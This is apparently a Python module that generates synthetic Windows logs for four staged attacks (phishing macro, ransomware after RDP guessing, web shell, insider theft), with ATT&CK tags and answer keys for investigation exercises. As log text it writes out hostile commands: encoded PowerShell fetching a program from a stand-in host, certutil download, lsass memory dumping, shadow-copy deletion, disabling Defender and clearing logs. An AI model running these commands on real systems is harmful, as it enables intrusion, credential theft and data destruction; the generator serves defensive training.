"""The attacks. They exist only as log lines: nothing here runs a program or opens a connection."""

from __future__ import annotations

import base64
from collections.abc import Callable, Iterator
from contextlib import contextmanager
from dataclasses import dataclass, field
from datetime import datetime, timedelta

from logtheater.office import EDGE, OFFICE, Office, person
from logtheater.world import POWERSHELL_EXE, SUFFIX, SYSTEM32, Host, Process, Session, User

_TRACE = "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\KERNELBASE.dll+2c13e|"
_EXPLORER = "C:\\Windows\\explorer.exe"
_PACKER = "C:\\Program Files\\7-Zip\\7z.exe"


@dataclass(frozen=True)
class Move:
    tag: str
    title: str
    technique: str
    tactic: str


@dataclass
class Plot:
    """Writes down what the attacker does while it happens."""

    office: Office
    moves: list[Move] = field(default_factory=list)
    facts: dict[str, str] = field(default_factory=dict)
    """Answers to the questions about this attack."""

    @contextmanager
    def move(self, title: str, technique: str, tactic: str) -> Iterator[None]:
        tag = f"attack-{len(self.moves) + 1}"
        self.moves.append(Move(tag, title, technique, tactic))
        with self.office.world.tagged(tag):
            yield

    def evil_site(self) -> tuple[str, str]:
        """A new name that looks like all the others."""
        world = self.office.world
        first = world.random.choice(["portal", "files", "sync", "static", "account", "assets", "share", "app"])
        second = world.random.choice(["north", "blue", "prime", "delta", "city", "nova", "river", "solid"])
        zone = world.random.choice(["example.com", "example.net", "example.org"])
        return f"{first}-{second}.{zone}", world.outside_address()

    def program_name(self) -> str:
        names = ["OneDriveSync", "AudioHelper", "PrintService", "EdgeCache", "ReaderUpdate", "NetMonitor"]
        return self.office.world.random.choice(names)


def _encoded(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode()


def _look_around(plot: Plot, parent: Process, time: datetime, commands: list[str]) -> datetime:
    world = plot.office.world
    with plot.move("The attacker looks around", "T1087.002", "Discovery"):
        console = world.run(parent, time, SYSTEM32 + "cmd.exe", "cmd.exe")
        for command in commands:
            time += world.between(4, 45)
            world.run(console, time, f"{SYSTEM32}{command.split()[0]}.exe", command)
    return time


def _beacon(plot: Plot, implant: Process, time: datetime, site: str, address: str, end: datetime) -> None:
    """The implant asks for orders again and again."""
    world = plot.office.world
    with plot.move("The program reports to its server", "T1071.001", "Command and Control"):
        while time < end:
            world.visit(implant, time, site, address)
            time += timedelta(minutes=5) + world.between(-20, 20)


def _facts(host: Host, user: User, address: str, site: str, path: str) -> dict[str, str]:
    return {
        "Which computer was attacked first?": host.name,
        "Whose account was used first?": user.name,
        "What is the address of the attacker's server?": address,
        "What is the name of the attacker's server?": site,
        "Where is the attacker's program?": path,
    }


def invoice(plot: Plot) -> None:
    """A document with a macro leads to the file server."""
    office, world = plot.office, plot.office.world
    user, shell = person(office, "office")
    host, files = shell.host, world.host("files")
    site, address = plot.evil_site()
    name = plot.program_name()
    path = f"C:\\Users\\{user.name}\\AppData\\Roaming\\{name}\\{name}.exe"
    time = office.morning + timedelta(hours=1) + world.between(0, 7200)
    with plot.move("A person opens a document from an e-mail", "T1566.001", "Initial Access"):
        folder = f"C:\\Users\\{user.name}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\7QK2M1XB\\"
        document = f"Invoice_{world.random.randrange(10000, 99999)}.docm"
        mail = world.silent(shell.session, OFFICE + "OUTLOOK.EXE")
        world.write(mail, time, folder + document)
        time += world.between(3, 12)
        word = world.run(mail, time, OFFICE + "WINWORD.EXE", f'"{OFFICE}WINWORD.EXE" /n "{folder}{document}"')
    with plot.move("Its macro starts PowerShell and downloads a program", "T1059.001", "Execution"):
        time += world.between(5, 25)
        source = f"https://{site}/{name.lower()}.dat"
        script = f"(New-Object Net.WebClient).DownloadFile('{source}','{path}'); Start-Process '{path}'"
        loader = world.run(word, time, POWERSHELL_EXE, f"powershell.exe -NoP -W Hidden -Enc {_encoded(script)}")
        world.script(loader, time + world.between(0.4, 1), script)
        world.visit(loader, time + world.between(1, 2), site, address)
        time += world.between(3, 6)
        world.write(loader, time, path)
        implant = world.run(loader, time + world.between(0.5, 2), path)
    first_contact = time + world.between(5, 15)
    with plot.move("The program will start with every logon", "T1547.001", "Persistence"):
        key = f"HKU\\{user.sid}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\{name}"
        world.set_value(implant, time + world.between(3, 9), key, path)
    time += world.between(900, 3000)
    commands = ["whoami /groups", 'net group "Domain Admins" /domain', "nltest /dclist:corp", "net view \\\\FS01"]
    time = _look_around(plot, implant, time, commands)
    admin = next(user for user in world.users if user.name == "svc_deploy")
    with plot.move("Passwords are read from the memory of lsass.exe", "T1003.001", "Credential Access"):
        time += world.between(300, 1200)
        world.open_process(implant, time, office.lsass[host.name], "0x1410", _TRACE + "UNKNOWN(000001E2B1F40A12)")
    with plot.move("A stolen account opens the file server", "T1021.002", "Lateral Movement"):
        time += world.between(600, 1800)
        session = world.log_on(files, admin, time, 3, host.address)
        world.install_service(files, time + world.between(1, 3), name, f"%SystemRoot%\\{name}.exe")
        time += world.between(3, 5)
        remote = world.run(office.services[files.name], time, f"C:\\Windows\\{name}.exe")
    archive = f"C:\\ProgramData\\{world.random.getrandbits(32):08x}.7z"
    with plot.move("Documents are packed into an archive", "T1560.001", "Collection"):
        time += world.between(300, 900)
        packed = world.run(remote, time, _PACKER, f'"{_PACKER}" a -mhe=on -pQ7r9 {archive} D:\\shares\\finance')
        time += world.between(20, 90)
        world.write(packed, time, archive)
    with plot.move("The archive leaves the network", "T1041", "Exfiltration"):
        time += world.between(60, 300)
        for _ in range(world.random.randrange(3, 7)):
            world.visit(remote, time, site, address)
            time += world.between(20, 70)
    world.log_off(session, time)
    _beacon(plot, implant, first_contact, site, address, time)
    plot.facts |= _facts(host, user, address, site, path) | {
        "Which document started it?": document,
        "Which account did the attacker use on the file server?": admin.name,
        "Which archive did the attacker make?": archive,
    }


def ransom(plot: Plot) -> None:
    """Guessed passwords on a remote desktop end with encrypted files."""
    office, world = plot.office, plot.office.world
    server, files = world.host("web"), world.host("files")
    address = world.outside_address()
    victim = next(user for user in world.users if user.name == "svc_deploy")
    time = world.start + timedelta(hours=19) + world.between(0, 3600)
    guesses = world.random.randrange(60, 180)
    with plot.move("Many passwords are tried on a remote desktop", "T1110.001", "Credential Access"):
        names = ["administrator", "admin", "backup", "test", "sql", victim.name]
        for number in range(guesses):
            name = victim.name if number == guesses - 1 else world.random.choice(names)
            world.log_on_failed(server, name, time, 10, address, known=name == victim.name)
            time += world.between(0.8, 5)
    with plot.move("One of them is right", "T1078.002", "Initial Access"):
        session = world.log_on(server, victim, time, 10, address)
        desktop = world.silent(session, _EXPLORER)
        time += world.between(40, 200)
        console = world.run(desktop, time, SYSTEM32 + "cmd.exe")
    account = world.random.choice(["support", "helpdesk", "webadmin", "sysop"]) + str(world.random.randrange(10, 99))
    with plot.move("The attacker makes an own administrator", "T1136.001", "Persistence"):
        time += world.between(20, 90)
        world.run(console, time, SYSTEM32 + "net.exe", f"net user {account} Pa55-w0rd /add")
        member = world.create_account(session, time + world.between(0.1, 0.5), account)
        time += world.between(4, 20)
        world.run(console, time, SYSTEM32 + "net.exe", f"net localgroup administrators {account} /add")
        world.add_to_administrators(session, time + world.between(0.1, 0.5), member)
    commands = ["whoami /priv", "net view /domain", "nltest /domain_trusts", "ping FS01 -n 1"]
    time = _look_around(plot, console, time, commands)
    with plot.move("The virus protection is switched off", "T1562.001", "Defense Evasion"):
        time += world.between(60, 300)
        key = "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender"
        command = f'reg add "{key}" /v DisableAntiSpyware /t REG_DWORD /d 1 /f'
        switch = world.run(console, time, SYSTEM32 + "reg.exe", command)
        world.set_value(switch, time + world.between(0.05, 0.2), key + "\\DisableAntiSpyware", "DWORD (0x00000001)")
    program = f"C:\\Windows\\Temp\\{plot.program_name()}.exe"
    with plot.move("The attacker goes on to the file server", "T1021.002", "Lateral Movement"):
        time += world.between(300, 1500)
        world.log_on(files, victim, time, 3, server.address)
        world.install_service(files, time + world.between(1, 3), program.rsplit("\\", 1)[-1][:-4], program)
        time += world.between(3, 5)
        locker = world.run(office.services[files.name], time, program)
    with plot.move("The shadow copies are deleted", "T1490", "Impact"):
        time += world.between(20, 60)
        command = "vssadmin delete shadows /all /quiet"
        inner = world.run(locker, time, SYSTEM32 + "cmd.exe", f"cmd.exe /c {command}")
        world.run(inner, time + world.between(0.05, 0.3), SYSTEM32 + "vssadmin.exe", command)
        time += world.between(1, 4)
        world.run(locker, time, SYSTEM32 + "bcdedit.exe", "bcdedit /set {default} recoveryenabled no")
    ending = "." + "".join(world.random.choices("abcdefghkmnpqrstuvwxyz", k=5))
    encrypted = 0
    with plot.move("The files are encrypted", "T1486", "Impact"):
        for share in ("finance", "sales", "projects"):
            time += world.between(0.1, 1)
            world.write(locker, time, f"D:\\shares\\{share}\\HOW_TO_RESTORE.txt")
            for number in range(world.random.randrange(30, 70)):
                time += world.between(0.05, 0.6)
                world.write(locker, time, f"D:\\shares\\{share}\\2026\\file-{number:03}.docx{ending}")
                encrypted += 1
    plot.facts |= {
        "Which computer was attacked first?": server.name,
        "Whose account was used first?": victim.name,
        "What address did the attacker come from?": address,
        "How many logons failed before the right password?": str(guesses),
        "Which account did the attacker create?": account,
        "Where is the attacker's program?": program,
        "What ending do the encrypted files have?": ending,
        "How many files were encrypted?": str(encrypted),
    }


def web_shell(plot: Plot) -> None:
    """A page that runs commands on the web server opens the way to the domain controller."""
    office, world = plot.office, plot.office.world
    server, control = world.host("web"), world.host("dc")
    pool = world.add_user("svc_web", "service")
    site, address = plot.evil_site()
    time = office.morning + timedelta(hours=2) + world.between(0, 10000)
    session = Session(server, pool, f"0x{world.random.randrange(0x10000, 0xFFFFFF):x}", 0)
    worker = world.silent(session, SYSTEM32 + "inetsrv\\w3wp.exe", 'w3wp.exe -ap "Shop"')
    page = f"C:\\inetpub\\wwwroot\\shop\\uploads\\{world.random.getrandbits(24):06x}.aspx"
    with plot.move("A page for commands appears in the upload folder", "T1505.003", "Persistence"):
        world.write(worker, time, page)
    time += world.between(60, 600)

    def command_of_page(command: str, moment: datetime) -> Process:
        console = world.run(worker, moment, SYSTEM32 + "cmd.exe", f'cmd.exe /c "{command}"')
        program = f"{SYSTEM32}{command.split()[0]}.exe"
        return world.run(console, moment + world.between(0.05, 0.2), program, command)

    with plot.move("The web server starts commands", "T1059.003", "Execution"):
        for command in ("whoami", "ipconfig /all", "tasklist /svc"):
            time += world.between(5, 60)
            command_of_page(command, time)
    name = plot.program_name()
    path = f"C:\\ProgramData\\{name}.exe"
    with plot.move("A program is downloaded with certutil", "T1105", "Command and Control"):
        time += world.between(100, 500)
        loader = command_of_page(f"certutil -urlcache -split -f https://{site}/{name.lower()}.txt {path}", time)
        world.visit(loader, time + world.between(0.3, 0.9), site, address)
        world.write(loader, time + world.between(1, 3), path)
    task = f"\\Microsoft\\Windows\\{name}"
    with plot.move("A scheduled task starts it as SYSTEM", "T1053.005", "Privilege Escalation"):
        time += world.between(60, 200)
        command_of_page(f"schtasks /create /tn {task} /tr {path} /sc minute /mo 30 /ru SYSTEM /f", time)
        world.create_task(session, time + world.between(0.3, 0.6), task, path, "")
        time += world.between(200, 1700)
        system = office.services[server.name].session
        planner = world.silent(system, SYSTEM32 + "svchost.exe", "svchost.exe -k netsvcs -p -s Schedule")
        implant = world.run(planner, time, path)
    first_contact = time + world.between(2, 9)
    with plot.move("The memory of lsass.exe is saved to a file", "T1003.001", "Credential Access"):
        time += world.between(300, 1500)
        lsass = office.lsass[server.name]
        dump = f"C:\\ProgramData\\{world.random.getrandbits(24):06x}.dmp"
        command = f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {lsass.pid} {dump} full"
        tool = world.run(implant, time, SYSTEM32 + "rundll32.exe", command)
        trace = _TRACE + "C:\\Windows\\System32\\comsvcs.dll+2a1f"
        world.open_process(tool, time + world.between(0.1, 0.3), lsass, "0x1fffff", trace)
        world.write(tool, time + world.between(0.4, 2), dump)
    admin = next(user for user in world.users if user.role == "admin" and not user.name.startswith("svc_"))
    with plot.move("An administrator's account opens the domain controller", "T1021.001", "Lateral Movement"):
        time += world.between(1200, 4000)
        remote = world.log_on(control, admin, time, 10, server.address)
        desktop = world.silent(remote, _EXPLORER)
        time += world.between(30, 90)
        console = world.run(desktop, time, SYSTEM32 + "cmd.exe")
    with plot.move("The log is cleared", "T1070.001", "Defense Evasion"):
        time += world.between(600, 1800)
        world.run(console, time, SYSTEM32 + "wevtutil.exe", "wevtutil cl Security")
        time += world.between(0.1, 0.3)
        world.clear_log(remote, time)
    _beacon(plot, implant, first_contact, site, address, time)
    plot.facts |= _facts(server, pool, address, site, path) | {
        "Where is the page for commands?": page,
        "What is the name of the scheduled task?": task,
        "Which administrator's account was stolen?": admin.name,
    }


def insider(plot: Plot) -> None:
    """An employee takes the documents home, without malware or a stolen account."""
    office, world = plot.office, plot.office.world
    user, _ = person(office, "office")
    host = next(host for host in world.hosts if host.owner == user)
    files = world.host("files")
    site, address = plot.evil_site()
    time = office.morning + timedelta(hours=11, minutes=30) + world.between(0, 5000)
    with plot.move("Someone comes back late in the evening", "T1078.002", "Initial Access"):
        session = world.log_on(host, user, time, 2)
        shell = world.run(world.silent(session, SYSTEM32 + "userinit.exe"), time + world.between(1, 3), _EXPLORER)
    folder = f"C:\\Users\\{user.name}\\Music\\mix"
    with plot.move("Whole shares are copied from the file server", "T1039", "Collection"):
        time += world.between(60, 200)
        console = world.run(shell, time, SYSTEM32 + "cmd.exe")
        for share in ("finance", "projects"):
            time += world.between(20, 60)
            command = f"robocopy \\\\FS01\\{share} {folder}\\{share} /E"
            copy = world.run(console, time, SYSTEM32 + "robocopy.exe", command)
            world.connect(copy, time + world.between(0.1, 0.5), files.address, 445, f"FS01.{SUFFIX}")
            world.log_on(files, user, time + world.between(0.2, 0.6), 3, host.address)
            time += world.between(200, 900)
    archive = f"C:\\Users\\{user.name}\\Music\\mix.7z"
    with plot.move("They are packed with a password", "T1560.001", "Collection"):
        time += world.between(30, 90)
        packed = world.run(console, time, _PACKER, f'"{_PACKER}" a -pSummer -mhe=on {archive} {folder}')
        time += world.between(30, 200)
        world.write(packed, time, archive)
    with plot.move("The archive goes to a private storage", "T1567.002", "Exfiltration"):
        time += world.between(60, 300)
        browser = world.run(shell, time, EDGE, f'"{EDGE}" --inprivate https://{site}/upload')
        for _ in range(world.random.randrange(4, 9)):
            time += world.between(30, 120)
            world.visit(browser, time, site, address)
    with plot.move("The traces are removed", "T1070.004", "Defense Evasion"):
        time += world.between(30, 200)
        world.run(console, time, SYSTEM32 + "cmd.exe", f"cmd.exe /c rmdir /s /q {folder} & del {archive}")
        world.log_off(session, time + world.between(30, 200))
    plot.facts |= {
        "Who took the documents?": user.name,
        "From which computer?": host.name,
        "Where did the documents go?": site,
        "What is the address of that place?": address,
        "Which archive was made?": archive,
    }


SCENARIOS: dict[str, Callable[[Plot], None]] = {
    "invoice": invoice,
    "ransom": ransom,
    "web-shell": web_shell,
    "insider": insider,
}
